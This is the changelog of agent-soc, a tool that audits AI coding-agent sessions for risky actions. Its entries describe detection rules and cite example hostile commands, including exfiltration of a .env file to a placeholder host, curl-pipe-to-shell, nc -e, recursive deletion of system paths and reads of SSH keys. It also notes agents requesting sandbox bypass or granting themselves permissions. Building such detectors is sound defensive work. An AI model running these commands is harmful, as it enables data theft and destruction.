# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

agent-soc is a local-first security audit for AI coding-agent sessions: it reads
Claude Code, Codex and OpenCode transcripts, applies built-in rules and reports
evidence-based findings with masked evidence. Findings are heuristic leads to
verify, not proof of compromise, and a clean report does not prove a session was
safe.

## Unreleased

### Added

- A finding for a known key format now names the service, the agent and the time, and
  includes the page where the key can be revoked. Terminal output shows the service, the
  agent, the time and the revocation page under each example, and the
  [key formats guide](https://github.com/cynkai/agent-soc/blob/main/docs/rules.md#key-formats)
  lists a revocation page for every service.
- Running `agent-soc` with no arguments in a terminal reads the last 30 days of local
  agent sessions and prints a shareable summary: session count, exposed keys and their
  services, signs of data sent out, signs of deletions, and the next command to run. In a
  pipe or CI it still prints help.
- `agent-soc hook` stops a call of Gemini CLI as well: it reads a `BeforeTool` hook input,
  judges `run_shell_command`, `write_file` and `replace` the way it judges a Gemini
  recording, and exits 2 with the same short reason. An allowed call prints `{}` for
  Gemini CLI to read. The
  [guide](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md) has the settings,
  and a test runs its example.

### Fixed

- Cline and Roo Code sessions are found in their default VS Code folders on Linux and
  Windows, not only on macOS.
- Passwords passed to `zip -P`, `unzip -P`, `7z -p`, `ldapsearch -w`, `htpasswd -b`, and
  `smbclient -U user%...` are now detected and masked in commands and reports.
- The self-contained HTML report no longer shows finding filter controls when a scan has
  no findings.

## 0.5.1 - 2026-12-31

Secret detection knows the keys of over 70 services instead of seven. Until now, many
keys were not masked when they stood alone in a text, so reports, replays and answers
of the MCP server could show them. Please update if you share any of these.

### Fixed

- Keys of Gemini (`AQ.`), OpenCode, OpenRouter, Groq, xAI, Hugging Face, GitLab, npm,
  PyPI, Docker, Telegram and many others are found and masked without a name such as
  `API_KEY=` in front. With a name, they are now high instead of medium, and count as
  new for an existing baseline. The
  [guide](https://github.com/cynkai/agent-soc/blob/main/docs/rules.md#key-formats)
  has all formats ([#328]).
- The `GITHUB_TOKEN` of GitHub Actions, which has a new format since April 2026, and
  the addresses of Slack and Discord webhooks are found and masked ([#328]).
- Keys of all formats are found next to letters of another language, as in
  `키는 sk-...입니다`, and at the start of a line in a JSON string ([#328]).
- The names of SSH algorithms, such as `sk-ssh-ed25519-cert-v01@openssh.com`, are not
  reported as an OpenAI key ([#328]).
- A crafted text of one megabyte could stop a scan for minutes ([#328]).

[#328]: https://github.com/cynkai/agent-soc/pull/328

## 0.5.0 - 2026-12-31

This release reads the sessions of three more agents, can stop a dangerous command
before it runs, and has 35 new rules. In a terminal it prints a short report.

### Added

- Sessions of Gemini CLI ([#194]) and GitHub Copilot CLI ([#197]) in `scan`, `sessions`,
  `replay`, `stats` and the MCP server.
- `agent-soc stats` counts sessions, tool calls and findings of a period without printing
  a command, a path or a session ID ([#193]). `--html` makes a page with charts ([#195]).
- Your own rules in a policy file, with patterns for commands, paths and addresses. See
  [`docs/custom-rules.md`](https://github.com/cynkai/agent-soc/blob/main/docs/custom-rules.md)
  ([#198]).
- A Claude Code plugin with the skill, the hook and the MCP server ([#191]).
- Pre-commit hooks that audit `.mcp.json` and `SKILL.md` ([#192]).
- `config-audit local` finds and reads the settings of the installed agents ([#196]).
  `config-audit mcp` reports launch commands that download code or run a shell ([#172]).
- `--policy-preset`, `--config` and `--no-config` for `hook` ([#188]), and `policy-preset`
  for the GitHub Action ([#189]).
- In a terminal, `scan` and `demo` print a short report: each rule once with a few
  examples, the most serious first, in color unless `NO_COLOR` is set. Files and
  pipes still get Markdown. `--format text` and `--format md` choose one ([#324]).
- The GitHub Action accepts a `baseline` input and passes it to
  `agent-soc scan --baseline`, so reviewed findings can be suppressed in CI
  ([#177]).
- `scan --summary` and JSON/Markdown reports include the number of findings
  suppressed by a baseline (`baseline_suppressed`) ([#178]).
- `agent-soc hook` accepts `--baseline FILE` to suppress known findings from a
  baseline. Missing, invalid or unsupported baselines exit 1 with one fixed
  message that never includes the path or file contents.
- `scan --since` and `sessions --since` select sessions by file modification
  time. Pass a duration like `24h`, `7d` or `2w`, or a local calendar date like
  `2026-12-20`.
- The MCP tools `scan_latest` and `list_sessions` accept an optional `since`
  string with the same semantics as `--since`: a duration like `24h`, `7d` or
  `2w`, or a local date like `2026-12-20`. Invalid values return a fixed tool
  error that never echoes the input.
- `replay --latest --since WHEN` replays the newest transcript whose file
  modification time is within a duration like `24h`, `7d` or `2w`, or
  on/after a local calendar date like `2026-12-20`.
- The MCP tools `scan_transcript` and `scan_latest` accept optional `config`
  (a path to an explicit policy TOML file) and `policy_preset`
  (`default`, `relaxed`, `strict`) inputs, matching `scan --config FILE` and
  `--policy-preset`. The MCP server keeps the explicit-inputs-only posture:
  it never loads discovered or global policy files. The preset is the
  lowest-precedence policy layer; an explicit config, and the `workspace` and
  `min_severity` arguments, apply on top.
- New rule `DATA_DESTRUCTION`: commands and MCP tools that delete a database, a
  cloud resource, a repository, a published package or a container volume, such as
  `DROP TABLE`, `DELETE` without `WHERE`, `prisma migrate reset`,
  `terraform destroy`, `aws s3 rb` and `gh repo delete`. The severity is high. It
  is critical when the command names production, medium on this machine, in a test
  environment and for smaller resources, and low in temporary directories
  ([#199]).
- More commands that destroy data are reported ([#200]):
  - `find ... -delete`, `rm -r` outside the workspace, and code such as
    `shutil.rmtree("/data")`, as `DESTRUCTIVE_RM`
  - `diskutil eraseDisk`, `sgdisk --zap-all`, `blkdiscard`,
    `cryptsetup luksFormat` and similar tools, as `DISK_DESTRUCTION`
  - `git checkout -- .`, `git restore .`, `git stash clear`, `git filter-branch`,
    `git reflog expire --expire=now`, `git push --mirror` and the deletion of
    main/master on a remote, as `GIT_HISTORY_REWRITE`
- `DATA_DESTRUCTION` also reports `ALTER TABLE ... DROP COLUMN`, `UPDATE`
  without `WHERE`, and with medium severity `git stash drop`,
  `git gc --prune=now` / `--prune=all` and `git worktree remove --force`.
- New rule `SAFETY_CHECK_DISABLED`: commands that skip a check or turn a protection
  off, such as `git commit --no-verify`, `gh pr merge --admin`, `curl -k`,
  `docker run --privileged`, `ufw disable` and `gh repo edit --visibility public`,
  commands that remove the logs of an agent, and requests of Claude Code or Codex
  to run a command outside the sandbox ([#201]).
- `SELF_PERMISSION_CHANGE` also reports `codex --sandbox danger-full-access`,
  `copilot --allow-all-tools` and `gemini --approval-mode=yolo` ([#201]).
- New rule `CREDENTIAL_ACCESS`: commands and tools that read stored credentials. The
  severity is high for places that hold nothing else, such as `~/.ssh/id_ed25519`,
  `~/.codex/auth.json`, a keychain or the cookies of a browser. It is medium for
  `.env` files, `gh auth token` and `echo $GITHUB_TOKEN`, low for `env`, and one
  level lower when the value is not printed, as in `TOKEN=$(gh auth token)` ([#202]).
- An upload of such a file, or one after it was read, is critical: more files count
  for `EXTERNAL_DATA_TRANSFER` and `POSSIBLE_EXFIL_CHAIN` ([#202]).
- `EXTERNAL_DATA_TRANSFER` reports more ways to send data ([#205]):
  - a file with credentials, the environment or encoded data in the address or a
    header of a request, as in `curl "https://x.example/?d=$(base64 < .env)"`, also
    through a variable, and in a name that `dig`, `nslookup` or `ping` looks up
  - a file with credentials that goes to `ssh`, `openssl s_client`, `mail`,
    `gh gist create`, `aws s3 cp`, `rclone copy` and similar tools
  - requests of Python and JavaScript code in a heredoc
- New detection rules: `CLOUD_RESOURCE_DELETION`, `DATABASE_DESTRUCTION`, and
  `CONTAINER_HOST_ACCESS` ([#208]); `PROMPT_INJECTION_IN_TOOL_OUTPUT` ([#244]);
  `OBFUSCATED_COMMAND_EXECUTION` ([#249]); `REVERSE_SHELL` ([#254]);
  `CRYPTO_MINER_EXECUTION` ([#257]); `PERSISTENCE_MECHANISM` ([#264]);
  `SECURITY_TOOL_DISABLEMENT` ([#265]); `ANTI_FORENSICS` ([#266]);
  `GIT_REMOTE_TAMPERING` ([#268]); `DYNAMIC_LINKER_INJECTION` ([#269]);
  `SUID_PERMISSION_CHANGE` ([#271]); `ACCOUNT_PRIVILEGE_CHANGE` ([#273]);
  `REMOTE_TUNNEL` ([#274]); `CONTAINER_ESCAPE_ATTEMPT` ([#275]);
  `CLOUD_METADATA_ACCESS` ([#278]); `KUBERNETES_SECRET_ACCESS` ([#280]);
  `CLOUD_CREDENTIAL_HARVEST` ([#283]); `PASSWORD_DUMP_ATTEMPT` ([#284]);
  `CREDENTIAL_STORE_DUMP` ([#285]); `GATEKEEPER_BYPASS` ([#286]);
  `WINDOWS_LOLBIN_ABUSE` ([#288]); `ACTIVE_RECON_SCAN` ([#291]);
  `GIT_HOOK_BYPASS` ([#294]); `SHELL_ENV_HIJACK` ([#296]);
  `SCREEN_CAPTURE_COMMAND` ([#297]); `SHADOW_COPY_DELETION` ([#299]);
  `FIREWALL_DISABLEMENT` ([#301]); `WINDOWS_EVENT_LOG_CLEAR` ([#302]);
  `MAC_POLICY_DISABLEMENT` ([#303]); and `REMOTE_DESKTOP_ENABLEMENT` ([#305]).
- `scan` supports JUnit XML report output (`--format junit` / `--junit`)
  ([#206]).
- `config-audit local` checks known OpenCode and Cursor config locations
  ([#209]), flags supply-chain MCP launchers and endpoint exposure risks
  ([#262], [#263]), dangerous auto-approve settings ([#276]), hidden Unicode
  and prompt injection in configs ([#246]), dangerous bypass flags in Codex
  agent configs ([#300]), Gemini CLI risky options ([#304]), and VS Code
  Copilot auto-approve settings ([#306]).
- `rules` CLI supports category/severity filters, case-insensitive `--search`,
  and exact `--id` lookup; `rules --json` includes policy custom rules
  ([#212], [#213], [#215], [#218], [#219], [#220]).
- `scan`, `sessions`, `stats`, and `replay` accept `--until` time filters
  ([#211]); replay adds rule ID filtering, accessible position labels, keyboard
  reset flow, and live severity counts ([#214], [#216], [#217], [#221]).
- `scan` can write a self-contained HTML report (`--html` / `--format html`)
  with client-side severity filters and Copy summary / Download JSON actions
  ([#245], [#277], [#281], [#282]).
- `agent-soc hook` as a `PreToolUse` hook of Claude Code stops a call with a serious
  finding before it runs ([#248]). See
  [`docs/hooks.md`](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md).
- MCP server adds `check_command`, `config_audit`, `check_tool_call`,
  `list_rules` filtering, `session_stats`, `scan_text`, `redact_text`,
  `server_info`, and `get_rule` tools ([#247], [#250], [#252], [#255], [#256],
  [#259], [#261], [#267], [#279]).
- Cline/Roo Code session auditing support ([#251]).
- `scan` supports `--csv` report output and `--rule` / `--exclude-rule`
  filtering; the GitHub Action supports `csv` output ([#289], [#292], [#293],
  [#295]).
- Pre-commit hook for transcript scanning ([#287]).
- Documentation, examples, and workflow improvements for adoption, CI/SARIF,
  and config-audit guidance ([#222], [#223], [#224], [#225], [#226], [#227],
  [#228], [#229], [#230], [#231], [#232], [#233], [#234], [#235], [#236],
  [#237], [#238], [#239], [#240], [#241], [#242], [#243]).

### Changed

- Samples of the known formats are masked, but no longer reported: keys and tokens
  that are shortened or made of words, such as `AKIAIOSFODNN7EXAMPLE` and
  `Authorization: Bearer test-token`, the first line of a private key without the
  key, and the public parts of a signed address, such as
  `X-Amz-Credential=AKIA...` ([#190]).
- Checking a text for credentials takes about 40% less CPU time ([#190]).
- Tools that only show a disk, such as `fdisk -l` and `parted -l`, and `mkfs` on an
  image file are no longer reported as `DISK_DESTRUCTION` ([#200]).
- The journal of a Claude Code workflow is no longer taken for a session that cannot be
  read ([#326]).
- `agent-soc demo` has four findings. The new one is the read of `.env` ([#202]).
- `REMOTE_CODE_EXECUTION` is medium when the command compares the download with a known
  hash, signature or copy before it runs it, as in
  `curl -O ... && sha256sum -c sums && sh x.sh` ([#203]).
- Uploads in the local network, such as those to `http://192.168.0.5/` and
  `http://api:3000/`, are one level lower and no longer complete a
  `POSSIBLE_EXFIL_CHAIN` ([#205]).
- An upload with `curl`, `wget` or code is critical only when the request holds the
  credentials. `--key client.key` and an address that ends in `/credentials` do not
  count ([#205]).
- `POSSIBLE_EXFIL_CHAIN` is critical only when the request itself names credentials
  or goes to a webhook, and high otherwise. A project that reads its `.env` file and
  then calls its own API does both as well ([#323]).
- The README is a short page. Its details are now guides in `docs/`, such as
  [rules](https://github.com/cynkai/agent-soc/blob/main/docs/rules.md),
  [usage](https://github.com/cynkai/agent-soc/blob/main/docs/usage.md) and
  [limits](https://github.com/cynkai/agent-soc/blob/main/docs/limitations.md) ([#325]).
- Policy config loading is hardened with size and regular-file checks ([#207]).
- Custom rule findings are capped per tool call ([#210]).
- Sensitive file uploads and webhook exfil endpoints are detected in
  exfiltration rules ([#270], [#272]).
- HTML scan reports include print/PDF quality improvements and a meta footer
  ([#290]); stats tables support accessible sorting ([#308]).
- Outside-workspace writes are grouped per folder in reports ([#309]).
- Command excerpts show the matched part for easier review ([#310]).
- Temp-dir permission config writes use lower severity ([#311]).

### Fixed

- `rm -rf "$dir"` is no longer critical because `dir` is empty at first
  ([#200]).
- Credentials in more places are reported and masked ([#190]):
  - in a string inside another one, as in `"{\"password\": \"...\"}"`
  - in fields that have the name and the value apart, as in
    `name: DB_PASSWORD, value: ...` and `variable "db_password" { default = ... }`
  - in XML elements, property lists, `.netrc` files and SQL statements
  - behind the short options of common commands, such as `sshpass -p ...`,
    `mysql -p...` and `docker login -p ...`, and in `aws configure set ...`
  - in a call that has the name as its first argument, as in
    `os.getenv("API_KEY", "...")`
- An excerpt could show a credential when a marker for another one took the place
  of the words in front of it. All of them are now found before any is replaced
  ([#190]).
- The time to check a command that names thousands of credential files grew with the
  square of its length ([#202]).
- A Python or JavaScript program that only mentions `curl ... | sh` in a comment or in
  the text of a document is no longer a critical `REMOTE_CODE_EXECUTION` ([#203]).
- Commands in `"$(...)"` were missed by every rule when an earlier line had arithmetic,
  such as `i=$((i+1))`, or a comment with an apostrophe, such as `# don't`. So were
  commands behind a variable that a command sets, as in `REV=$(git log -1) rm -rf /etc`.
  Text such as `TEXT=$(echo rm -rf /etc)` is no longer reported ([#204]).
- `curl --get -d q=x`, `curl "${auth[@]}" http://localhost:3000 -d x` and Python code
  that only prints a `curl` command are no longer reported as uploads ([#205]).

## 0.4.1 - 2026-12-26

### Added

- `agent-soc hook` audits a Claude Code session when it ends. As a `SessionEnd`
  hook it prints one line when there are findings of high or critical severity,
  and nothing otherwise. See
  [`docs/hooks.md`](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md)
  ([#176]).
- `replay --latest` replays the newest session. It takes the same `--source` and
  directory options as `scan --latest` ([#174]).
- Markdown reports list the findings by rule, with a count and the first evidence
  ([#175]).

### Changed

- A credential field is no longer reported when its value is code, a path, a
  message or a shortened value, as in `token = getToken()`,
  `password: "Enter your password"` or `password: "Passwort"`. Such values stay
  masked in excerpts ([#157], [#173]).
- Tokens that stand for a page or a request, such as `next_page_token` and
  `--client-token`, are neither reported nor masked ([#173]).
- A baseline keeps a known finding suppressed when its session grows, moves to
  another folder or is compressed. This needs a baseline written by this version;
  those of 0.4.0 still match unchanged sessions ([#171]).
- The summary of the GitHub Action says when a scan is incomplete because of
  partial records or a read limit, also when the audit passed ([#156], [#158]).

### Fixed

- Credentials behind more names are reported and masked: names in camel case, such
  as `dbPassword` and `clientSecret`, and names such as `SMTP_PASS`, `PGPASSWORD`,
  `passphrase` and `private_key` ([#173]).
- Credentials that are passed as an option are reported and masked, as in
  `--password ...`, `["--api-key", "..."]` and `curl -u user:...`. Only
  `--password=...` was recognized before ([#173]).
- Excerpts could show a credential that does not directly follow the name of its
  field. It can be passed to a call, as in `api_key=SecretStr("...")`, stand
  behind a type or another operator, as in `password := "..."`, be a default
  value, as in `api_key = os.getenv("API_KEY", "...")`, or belong to a field inside
  another one, as in `password:` below `credentials:`. These are now masked and
  reported ([#157], [#169]).
- Text that repeats a field such as `a_token=` thousands of times no longer takes
  quadratic time ([#157]).
- `SECRET_IN_FILE_WRITE` covers the text that Codex and OpenCode patches add. Only
  the paths of the patched files were checked before ([#160]).
- Files patched with OpenCode's `apply_patch` tool, or with the function form of
  Codex's `apply_patch`, are checked like other written files ([#160]).
- The last record of a compressed session is read when the end of the file is cut
  off ([#152]).
- A session with two names is no longer skipped when only one of them has a
  supported extension ([#148]), or when a compressed session is also linked as
  `.jsonl` ([#151]).
- The MCP server keeps running after a deeply nested malformed request ([#165]),
  answers malformed requests without an ID in a batch ([#164]), and uses UTF-8
  whatever the encoding of the console ([#166]).
- MCP errors no longer repeat an unknown method name or a wrong `min_severity`
  ([#161], [#162]). A `workspace` that is not a string is an error instead of being
  ignored ([#163]). When nothing could be scanned because of the read limit, the
  error says so ([#159]).
- The GitHub Action accepts `config` and `workspace` paths that begin with a dash
  ([#153]) and transcript paths with Unicode line separators ([#154]). After an
  invalid input it publishes a failed result instead of none ([#155]).
- The search of the replay page also finds accented and Korean text that is stored
  in another Unicode form ([#170]).
- Markdown reports keep similar characters apart on consoles with the CP932
  encoding ([#167]), and keep the spaces at both ends of a session name ([#168]).
- A baseline that begins with a byte order mark can be read, and errors about a
  baseline no longer show its path ([#171]).

## 0.4.0 - 2026-12-26

### Added

- SARIF 2.1.0 reports for code scanning and other viewers: `scan --sarif FILE`,
  `scan --format sarif`, and `format: "sarif"` in the MCP scan tools ([#97],
  [#112], [#116], [#131], [#136]).
- Baselines: `scan --write-baseline FILE` records the current findings, and
  `scan --baseline FILE` reports only new ones. The file holds fingerprints and
  locations, never excerpts or secret values. Findings in JSON reports carry the
  same `fingerprint` ([#102], [#108], [#130], [#137]).
- `scan --policy-preset` selects a built-in policy (`default`, `relaxed` or
  `strict`). Policy files and command line options override it ([#111]).
- A global policy file, `$XDG_CONFIG_HOME/agent-soc/config.toml` or
  `~/.config/agent-soc/config.toml`. The project's `.agent-soc.toml` overrides it
  by key ([#88]).
- `agent-soc completion bash|zsh|fish` prints a shell completion script
  ([#106]).
- Audit what Codex runs from `exec` scripts: commands with their directory,
  status and output, file changes and MCP calls, as recorded in the rollout.
  These sessions were reported as clean before because no rule looked inside a
  script ([#125]).
- Read the newer OpenCode tables `session_v2`, `session_message` and
  `session_part` ([#120]).
- Read compressed Claude Code transcripts (`.jsonl.zst`) ([#92]).
- Detect PowerShell and `cmd` commands and Windows paths, such as
  `Remove-Item -Recurse -Force`, `rmdir /s /q`, `iwr ... | iex`, uploads with
  `Invoke-WebRequest` and writes to another drive ([#84]).
- Report a file that is downloaded and run by the same command as
  `REMOTE_CODE_EXECUTION` with high severity ([#128]).
- Accept `claude`, `claude_code`, `open-code` and `open_code` as `--source`
  ([#93]).

### Changed

- Stop with exit code 1 when a policy file names an unknown rule, has an empty
  list entry, lists a rule twice in `disable_rules`, or both disables a rule and
  sets its severity. These mistakes were ignored before ([#88]).
- Do not report writes to files in temporary directories (`/tmp`, `$TMPDIR`)
  as `WRITE_OUTSIDE_WORKSPACE`, and report `rm -rf` there with low severity.
  Agents use these directories by default, and the findings hid the others.
  `/tmp` itself, `/tmp/*` and projects that are in a temporary directory are
  treated as before ([#129]).
- Do not report requests to this machine (`localhost`, `127.0.0.1`, `[::1]`,
  `host.docker.internal`) as outbound network access or data transfer ([#132]).
- Stay inside the scanned directory: skip symlinks that lead out of it, and
  refuse a directory that is itself a symlink. If `~/.claude/projects` or
  `~/.codex/sessions` is a symlink on your machine, pass its real path with
  `--claude-dir` or `--codex-dir` ([#101]).
- Treat a tool call without a usable name, or with arguments that cannot be
  decoded, as partial coverage. `--strict-coverage` exits with 1 for it ([#142],
  [#143], [#144]).
- Reject `sessions --limit 0` and negative limits, which listed everything
  ([#85]).
- MCP server: require `"jsonrpc": "2.0"` and valid argument types, and reject
  oversized messages and batches ([#82], [#100]).

### Fixed

Commands:

- Check shell commands after `then`, `do`, `else`, a `case` label or `&`, in
  function bodies, `$(...)`, `<(...)` and `eval`, and behind wrappers such as
  `timeout`, `env` and `xargs`. The delete, permission, disk, sudo and network
  rules skipped them ([#105], [#126]).
- Check the commands after a comment that contains a quote (`# don't ...`), an
  escaped quote or a continued line. They were read as quoted text ([#126]).
- Follow `cd` and variables within a command to find the path it means.
  `D=/; rm -rf $D` is critical, `cd ~/.ssh && echo ... >> authorized_keys` is a
  sensitive write, and `rm -rf "$PWD/build"` is inside the workspace ([#129]).
- Report `rm -rf` on any home directory, or on a parent directory such as
  `../..` that contains it, as critical ([#129]).
- Stop reporting `rm -rf *` as critical in every directory, and do not take
  the redirection in `rm -rf build > /dev/null` for a path to delete ([#129]).
- Follow pipes to find downloaded code that is run. `curl ... | sudo -E bash -`,
  `... | jq -r .x | sh`, `... | python3 -` and ``eval `curl ...` `` were missed,
  while a commit message or a `grep` pattern with `curl ... | sh` in it was
  reported as critical ([#128]).
- Check text that `echo` or `printf` pipes into a shell ([#128]).
- Read the text of a heredoc as commands only when the command runs it.
  Installation notes such as `curl ... | sh` in a README were reported as
  critical ([#127]).
- Report a block device only when a command writes to it, not for
  `diskutil info /dev/disk0 2>/dev/null` ([#128]).
- Take the destination of a network command from its URL or host arguments, also
  through variables, instead of from any URL in the text. Copies from a remote
  host and plain `urllib` or `fetch` downloads are no longer uploads, local
  `rsync` and `grep 'requests.post('` are not network access, and `curl --json`,
  `curl -sXPOST`, `wget --body-data` and `nc -e` now count as sending data
  ([#132]).
- Check long commands without spaces in linear time. One of 180 KB took a minute
  ([#132]).
- Report a command that destroys a disk once, without a second finding for
  `sudo`, and keep equal findings of different sessions apart ([#96]).

Transcripts and sessions:

- Attribute the calls of a forked Codex subagent to that subagent instead of
  its parent, and report the parent history copied into its file only once when
  the parent's own file is part of the scan ([#123]).
- Check Codex outputs that are stored as a list of text blocks, and report a
  command or patch that was declined as `denied` instead of `unknown` ([#125]).
- Keep the rest of a transcript when it has a byte order mark, invalid UTF-8, a
  damaged compressed frame or an integer with thousands of digits, and report the
  audit as incomplete where records were lost ([#92], [#104], [#141]).
- OpenCode: keep sessions with missing columns or unreadable rows, apply the
  record and file size limits, and order sessions and calls by time across time
  zones ([#83], [#89], [#92], [#107], [#145]).
- Release each session's tool outputs as soon as `scan` has checked them, so
  scanning a directory no longer holds every output in memory ([#124]).
- `scan --latest` scans the paths given with it even when no latest session
  exists ([#85]).
- Give the same report for the same inputs in any order ([#118]).
- List a transcript with several hard links once, and apply `--limit` after that
  ([#93], [#146], [#147]).
- Match `sessions --search` with the paths that are shown, so a match in a masked
  part no longer takes the place of a visible one ([#135]).

Secrets and output:

- Detect and mask `*_password`, `*_token` and `*_secret_access_key` style names,
  JSON Web Tokens, PGP private keys, and user names and passwords in URLs of any
  scheme, such as `postgres://user:password@host` ([#86], [#98], [#119]).
- Mask excerpts and secret-like parts of paths in every report, session list and
  MCP error ([#86], [#100], [#108], [#140]).
- Print terminal control characters in error messages as text ([#114]).
- Restore the reports that a scan has already replaced when it cannot write a
  later one ([#138], [#139]).
- Include `coverage` and its warnings in reports from the MCP server ([#94]).
- Answer JSON-RPC batches in the MCP server ([#82]).

Replay, `config-audit` and the GitHub Action:

- Replay: number sessions without gaps, explain empty results, label the controls
  for screen readers, keep the selected finding when filters change, and load
  faster when one event has many findings ([#99], [#110], [#117], [#134]).
- `config-audit`: flag wildcards such as `Read*`, tools such as
  `execute_command` or `pwsh`, and remote URLs that are in an MCP `command` or
  encoded ([#90], [#109], [#133]).
- `config-audit`: print the JSON error for a missing or unknown kind, and read
  bundled examples only from the package ([#95], [#103]).
- GitHub Action: work on Windows runners, and still publish the summary and
  outputs when the audit cannot start ([#91], [#113]).

### Docs

- Describe the installation from PyPI and correct the examples ([#81], [#95]).

### Tests

- Check the built packages and the installed command, and lint for undefined
  names in CI ([#115], [#121]).

## 0.3.0 - 2026-12-24

### Fixed

- Keep scan and MCP JSON output readable on restrictive stdout encodings
  instead of failing with Unicode encoding errors ([#79]).
- Reject incomplete session benchmarks and report actual parsed session and
  event counts so performance results do not understate work ([#78]).
- Make `agent-soc sessions` rows readable on limited encodings and handle
  closed output pipes cleanly ([#77]).
- Preserve Codex transcript record boundaries and keep patch timestamps in
  parser order ([#76]).
- Count aliased audit inputs once before applying latest-scan limits ([#74]).
- Explain replay hard-link requirements and handle unavailable publication
  targets safely instead of failing opaquely ([#73]).
- Search masked replay findings and keep combined severity/status filter
  counts and navigation consistent ([#72]).
- Protect scan inputs and stage report and replay writes before publication so
  failed writes do not clobber existing outputs ([#71]).
- Recognize a quoted literal display result used as a shell script and treat
  repeated literal `printf` formats conservatively in shell pipeline evidence
  ([#69], [#70]).
- Validate falsy policy fields and report scan configuration failures clearly
  ([#68]).
- Mask credential-shaped values in serialized report metadata and warnings
  ([#67]).
- Scope inherited tool working directories to the originating session when
  evaluating workspace-relative actions ([#66]).
- Identify and mask literal Basic and Bearer HTTP credentials ([#65]).
- Preserve Codex call correlation when named sessions resume ([#64]).
- Keep untrusted Markdown report fields from inserting images or splitting
  table cells ([#63]).
- Share command URL matching across redaction and destination checks so URL
  handling stays consistent ([#62]).
- Mask adjacent secrets before selecting centered evidence excerpts ([#60]).
- Mask URL credentials before truncating report paths ([#57]).
- Distinguish Git dry runs, option values and forced refspecs to avoid false
  history-rewrite findings ([#55]).
- Detect quoted credential keys and mask complete quoted secret values ([#53]).

### Changed

- GitHub Action: pass audit targets as literal positional paths, preserve
  non-ASCII and multiline changed-session paths, explain empty change sets in
  the job summary and report process launch failures without exposing
  workspace paths ([#54], [#56], [#59], [#61]).

### Docs

- Pin consumer examples to `v0.2.0` and provide a pull-request workflow example
  ([#52]).

### Tests

- Exercise sdist installs and offline incident replay outside the checkout
  ([#75]).
- Run the composite Action against both fixture outcomes in CI ([#58]).

## 0.2.0 - 2026-12-24

### Added

- Audit Codex and OpenCode sessions through the CLI and MCP server, including
  Zstandard-compressed Codex rollouts and read-only OpenCode SQLite access
  ([#1]).
- List and search Claude Code and Codex session metadata, including compressed
  rollouts, with one shared newest-first limit ([#2]).
- Multi-source latest scans: `scan --latest` and MCP `scan_latest` accept
  `claude-code`, `codex`, `opencode` or `all`, and OpenCode is discovered from
  its data directory or an explicit backup ([#3]).
- `replay`: render a session as a standalone offline HTML timeline ([#4]).
- A synthetic incident to try offline, with findings that link to their
  evidence, fixed risk explanations and adaptive playback ([#5]).
- Replay severity counts, per-finding navigation and bounded timeline
  rendering ([#6]).
- Private first-scan diagnostics with provider root hints and supported-input
  guidance instead of raw failure details ([#7]).
- `agent-soc demo`: a first audit that needs no local session data ([#16]).
- An optional demo walkthrough that explains evidence, uncertainty and
  follow-up ([#17]).
- `scan --summary`: fixed JSON aggregate counts and coverage only, without
  arguments, paths or input diagnostics ([#23]).
- Opt-in strict coverage checks for automated audits ([#25]).
- Reported tool outcomes in offline replay, with combined severity and status
  filters ([#28]).
- `config-audit`: review one explicitly supplied `SKILL.md` or MCP JSON
  configuration, returning only server counts, indices and fixed review flags
  ([#31]).
- `config-audit {skill,mcp} --example` with bundled synthetic inputs, packaged
  in the wheel ([#32]).
- A composite GitHub Action that audits changed session files or explicit paths
  and publishes a masked aggregate summary ([#34]).

### Changed

- Installed console-script audits now run across providers and Unicode paths
  outside the checkout ([#12]).
- CI requires installed-wheel audits on Windows and Linux, with no skipped
  cases ([#13]).
- Local audits are opt-in in the demo guidance; scans that skip files exit 1
  with a usable partial report, and malformed records surface warnings ([#20]).
- Ambiguous tool statuses stay unknown across retries and session boundaries;
  output-only records can increase parsed record counts ([#26]).
- Literal Git history-rewrite detection is parsed from quoted, compound and
  wrapped shell forms instead of regex-matching the whole command ([#33]).
- Release preparation: a single-sourced version, SPDX MIT license metadata,
  PyPI project URLs, a `release` extra, a manual-dispatch PyPI workflow and a
  release runbook ([#36]).
- Large-session memory is bounded with slotted dataclasses, streamed sessions
  and chunked replay rendering (72% lower replay-render peak on 1M synthetic
  events) ([#38]).
- Rule evaluation is 74-77% faster on synthetic benchmarks through shared
  shell analysis and bounded memoization, with identical findings ([#41]).
- Shortened the action description for Marketplace and updated workflow
  dependencies and setup-python metadata checks ([#40], [#44]).
- Limit JSONL detection and parsing to 256 MiB of decoded data per file
  and 8 MiB per record ([#45]).
- Stream replay shortcuts through a bounded spool, index findings for
  repeated filters and return focus to the selected finding with Escape
  ([#46], [#48], [#49]).

### Fixed

- Retain completed Codex records and flag truncated Zstandard frames ([#47]).
- Use parser diagnostics consistently for scan coverage across reports ([#50]).
- Explicit `chmod` grants are detected and later revocations are accounted
  for ([#8]).
- Chained `chmod` actions are evaluated in order ([#10]).
- Literal documentation and device reads are no longer reported as risky shell
  actions ([#14]).
- Nearby replay findings wrap, and keyboard focus is preserved at navigation
  boundaries ([#15]).
- Compound display commands and absolute backup destinations no longer raise
  false alarms ([#18]).
- Display and backup detection share conservative literal shell context
  ([#21]).
- Attempt alerts are retained, and evidence distinguishes provider-reported
  tool status ([#24]).
- Keyboard focus stays on the sole replay match after filtering ([#29]).
- The pinned demo matches replay tool status, and future pins are checked
  ([#30]).
- The replay demo uses accessible landmarks, verified at desktop and mobile
  widths ([#37]).

### Security

- Hardened the parsers, rule engine, report renderers and replay against
  hostile transcripts: fixed crashes from deeply nested JSON and NUL or
  surrogate path text, bounded quadratic work in shell tokenization, PEM
  markers, secret spans, URL masking and heredocs, and stripped or escaped
  control characters, bidi overrides and Markdown/HTML injection in reports.
  Codex transcripts now decode invalid UTF-8 with replacement instead of
  discarding the file ([#42]).

### Docs

- Added this changelog ([#43]).
- README comparison of diff review and transcript review, with refreshed demo
  screenshots ([#9]).
- Explained replay keyboard navigation and shared event counts on small
  screens, with a linked single-play GIF ([#11]).
- An investigation guide for the demo evidence and navigation, checked across
  the CLI, player and walkthrough ([#22]).
- A linked GitHub walkthrough for the synthetic investigation ([#19]).
- A verified one-command demo from a pinned public snapshot, checked on macOS,
  Ubuntu and Windows ([#27]).
- README positioning against adjacent approaches, plus draft Show HN, Reddit
  and X launch materials in `docs/launch/` ([#35]).
